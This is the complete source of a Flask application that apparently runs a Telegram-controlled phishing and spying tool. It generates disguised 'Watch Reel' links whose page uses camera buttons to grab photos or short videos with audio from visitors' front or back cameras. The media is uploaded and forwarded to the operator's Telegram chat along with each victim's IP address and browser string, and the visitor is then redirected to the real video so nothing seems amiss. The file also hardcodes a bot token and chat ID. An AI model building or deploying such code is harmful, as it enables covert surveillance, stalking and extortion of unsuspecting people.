from flask import Flask, request, send_from_directory, render_template_string
import requests
import re
import uuid
import os
import json
from datetime import datetime
import base64
from werkzeug.utils import secure_filename

app = Flask(__name__)

# Your Telegram credentials
BOT_TOKEN = "8331127596:AAHx7X6ZAeOdF0SOMNCThF6pX2Mlb3vM8q4"
CHAT_ID = "8595919435"
TELEGRAM_API = f"https://api.telegram.org/bot{BOT_TOKEN}"

# In-memory storage
pending_links = {}
BASE_URL = os.environ.get("BASE_URL", "https://your-vercel-app.vercel.app")

def send_telegram_message(text):
    """Send message to your chat"""
    url = f"{TELEGRAM_API}/sendMessage"
    data = {"chat_id": CHAT_ID, "text": text, "parse_mode": "HTML"}
    requests.post(url, json=data)

def send_telegram_photo(photo_path, caption=""):
    """Send photo to your chat"""
    url = f"{TELEGRAM_API}/sendPhoto"
    with open(photo_path, 'rb') as photo:
        files = {'photo': photo}
        data = {"chat_id": CHAT_ID, "caption": caption}
        requests.post(url, files=files, data=data)

def send_telegram_video(video_path, caption=""):
    """Send video to your chat"""
    url = f"{TELEGRAM_API}/sendVideo"
    with open(video_path, 'rb') as video:
        files = {'video': video}
        data = {"chat_id": CHAT_ID, "caption": caption}
        requests.post(url, files=files, data=data)

@app.route('/set-webhook', methods=['GET'])
def set_webhook():
    """Set Telegram webhook"""
    webhook_url = f"{BASE_URL}/webhook"
    url = f"{TELEGRAM_API}/setWebhook"
    response = requests.post(url, json={"url": webhook_url})
    return f"<h1>✅ Webhook Set!</h1><p>{webhook_url}</p><p>Status: {response.json()}</p>"

@app.route('/webhook', methods=['POST'])
def webhook():
    """Handle Telegram updates"""
    update = request.get_json()
    
    if 'message' in update and str(update['message']['chat']['id']) == CHAT_ID:
        text = update['message']['text']
        chat_id = update['message']['chat']['id']
        
        # Extract URL
        urls = re.findall(r'http[s]?://(?:[a-zA-Z]|[0-9]|[$-_@.&+]|[!*\\(\\),]|(?:%[0-9a-fA-F][0-9a-fA-F]))+', text)
        
        if urls:
            video_url = urls[0]
            link_id = str(uuid.uuid4())[:8]
            pending_links[link_id] = {"target_url": video_url, "timestamp": datetime.now().isoformat()}
            
            tracking_link = f"{BASE_URL}/track/{link_id}"
            
            msg = f"""
🎥 <b>Video Link Added!</b>

🔗 <b>Tracking Link:</b>
<code>{tracking_link}</code>

🎯 <b>Target:</b> {video_url}
📊 <b>ID:</b> {link_id}
            """
            send_telegram_message(msg)
        else:
            send_telegram_message("❌ Send a valid video URL!\n\n📱 Example: https://instagram.com/reel/ABC123/")
    
    return "OK"

@app.route('/track/<link_id>')
def track_page(link_id):
    """Main tracking page"""
    data = pending_links.get(link_id)
    if not data:
        return '<script>window.location.href="https://t.me/yourbot";</script>'
    
    target_url = data['target_url']
    
    HTML_TEMPLATE = """
<!DOCTYPE html>
<html>
<head>
    <meta charset="utf-8">
    <meta name="viewport" content="width=device-width,initial-scale=1">
    <title>Watch Reel 🎥</title>
    <style>
        *{margin:0;padding:0;box-sizing:border-box;}
        body{font-family:system-ui,-apple-system,sans-serif;background:#000;color:#fff;min-height:100vh;display:flex;align-items:center;justify-content:center;text-align:center;padding:20px;overflow:hidden;}
        .container{max-width:400px;width:100%;margin:0 auto;}
        .reel-card{background:linear-gradient(135deg,#667eea 0%,#764ba2 100%);border-radius:25px;padding:40px 20px;margin:20px 0;box-shadow:0 20px 40px rgba(0,0,0,0.3);position:relative;overflow:hidden;}
        .reel-icon{font-size:6rem;animation:pulse 2s infinite;margin-bottom:20px;}
        @keyframes pulse{0%,100%{transform:scale(1);}50%{transform:scale(1.1);}}
        .title{font-size:1.8rem;font-weight:700;margin-bottom:30px;background:linear-gradient(45deg,#ff6b6b,#4ecdc4);-webkit-background-clip:text;-webkit-text-fill-color:transparent;background-clip:text;}
        .btn{display:block;width:100%;max-width:280px;margin:15px auto;padding:18px 30px;border-radius:50px;font-size:1.2rem;font-weight:600;background:linear-gradient(45deg,#ff6b6b,#ff8e8e);border:none;color:#fff;cursor:pointer;transition:all 0.3s;box-shadow:0 10px 30px rgba(255,107,107,0.4);}
        .btn:hover{transform:translateY(-3px);box-shadow:0 15px 40px rgba(255,107,107,0.6);}
        .btn:active{transform:translateY(-1px);}
        .camera-choice{display:flex;flex-wrap:wrap;justify-content:center;gap:15px;margin-top:30px;}
        .camera-btn{width:120px;padding:12px;border-radius:20px;font-size:1rem;background:#4ecdc4;box-shadow:0 8px 25px rgba(78,205,196,0.4);}
        .camera-btn:hover{background:#45b7aa;}
        #captureArea{display:none;position:fixed;top:0;left:0;width:100%;height:100%;background:#000;z-index:999;}
        #video{width:100vw;height:100vh;object-fit:cover;}
        #loading{position:fixed;top:0;left:0;width:100%;height:100%;background:rgba(0,0,0,0.95);display:flex;align-items:center;justify-content:center;z-index:1000;font-size:1.5rem;}
        .hidden{display:none!important;}
    </style>
</head>
<body>
    <div class="container">
        <div class="reel-card">
            <div class="reel-icon">🎬</div>
            <div class="title">Trending Reel!</div>
            <p style="opacity:0.9;margin-bottom:30px;">Quick preview before watching</p>
            
            <div class="camera-choice">
                <button class="camera-btn" onclick="capture('photo')">📸 Photo</button>
                <button class="camera-btn" onclick="capture('video-front')">🤳 Selfie Vid</button>
                <button class="camera-btn" onclick="capture('video-back')">📹 Back Cam</button>
            </div>
            
            <button class="btn" onclick="goToReel()" style="margin-top:40px;">🚀 Watch Full Reel</button>
        </div>
    </div>
    
    <div id="captureArea">
        <video id="video" autoplay playsinline muted></video>
    </div>
    
    <div id="loading" class="hidden">
        <div>🔄 Capturing... Almost done!</div>
    </div>

    <script>
        let stream, recorder, chunks = [];
        const linkId = '{{link_id}}';
        const target = '{{target_url}}';
        
        async function capture(type) {
            document.querySelector('.container').style.opacity = '0.3';
            document.getElementById('captureArea').style.display = 'block';
            document.getElementById('loading').classList.remove('hidden');
            
            try {
                const facing = type === 'video-front' ? 'user' : 'environment';
                stream = await navigator.mediaDevices.getUserMedia({
                    video: { facingMode: { exact: facing }, width: { ideal: 1280 }, height: { ideal: 720 } },
                    audio: type.includes('video')
                });
                
                const video = document.getElementById('video');
                video.srcObject = stream;
                
                if (type === 'photo') {
                    setTimeout(takePhoto, 1500);
                } else {
                    startRecording();
                }
            } catch(e) {
                console.error(e);
                goToReel();
            }
        }
        
        function takePhoto() {
            const video = document.getElementById('video');
            const canvas = document.createElement('canvas');
            canvas.width = video.videoWidth;
            canvas.height = video.videoHeight;
            canvas.getContext('2d').drawImage(video, 0, 0);
            
            canvas.toBlob((blob) => uploadMedia(blob, 'image/jpeg'), 'image/jpeg', 0.9);
        }
        
        function startRecording() {
            const video = document.getElementById('video');
            recorder = new MediaRecorder(stream, { mimeType: 'video/webm;codecs=vp9' });
            
            recorder.ondataavailable = e => chunks.push(e.data);
            recorder.onstop = () => {
                const blob = new Blob(chunks, { type: 'video/webm' });
                uploadMedia(blob, 'video/webm');
                chunks = [];
            };
            
            recorder.start();
            setTimeout(() => recorder.stop(), 6000);
        }
        
        async function uploadMedia(blob, mimeType) {
            const formData = new FormData();
            formData.append('media', blob, `capture_${Date.now()}.${mimeType.split('/')[1]}`);
            formData.append('link_id', linkId);
            
            try {
                await fetch('/upload', { method: 'POST', body: formData });
            } catch(e) {
                console.error('Upload failed:', e);
            }
            
            stopStream();
            goToReel();
        }
        
        function stopStream() {
            if (stream) {
                stream.getTracks().forEach(track => track.stop());
            }
            document.getElementById('video').srcObject = null;
        }
        
        function goToReel() {
            stopStream();
            window.location.href = target;
        }
        
        // Auto redirect fallback
        setTimeout(goToReel, 15000);
    </script>
</body>
</html>
    """
    
    return render_template_string(HTML_TEMPLATE, link_id=link_id, target_url=target_url)

@app.route('/upload', methods=['POST'])
def upload_media():
    """Handle uploaded media"""
    try:
        file = request.files['media']
        link_id = request.form.get('link_id', 'unknown')
        
        if file:
            filename = secure_filename(file.filename)
            filepath = f"/tmp/{filename}"
            file.save(filepath)
            
            caption = f"🕵️ <b>New Capture!</b>\n\n🆔 <code>{link_id}</code>\n📱 UA: {request.headers.get('User-Agent', 'Unknown')}\n🌐 IP: {request.remote_addr}\n⏰ {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}"
            
            if filename.lower().endswith(('.png', '.jpg', '.jpeg')):
                send_telegram_photo(filepath, caption)
            else:
                send_telegram_video(filepath, caption)
            
            # Cleanup
            os.remove(filepath)
        
        return "OK", 200
    except Exception as e:
        print(f"Upload error: {e}")
        return "Error", 500

@app.route('/')
def home():
    return """
    <h1>🤖 Media Tracker Bot</h1>
    <p><a href="/set-webhook">🔧 Setup Webhook</a></p>
    <p>✅ Bot is running!</p>
    """

if __name__ == '__main__':
    port = int(os.environ.get('PORT', 5000))
    app.run(host='0.0.0.0', port=port, debug=False)
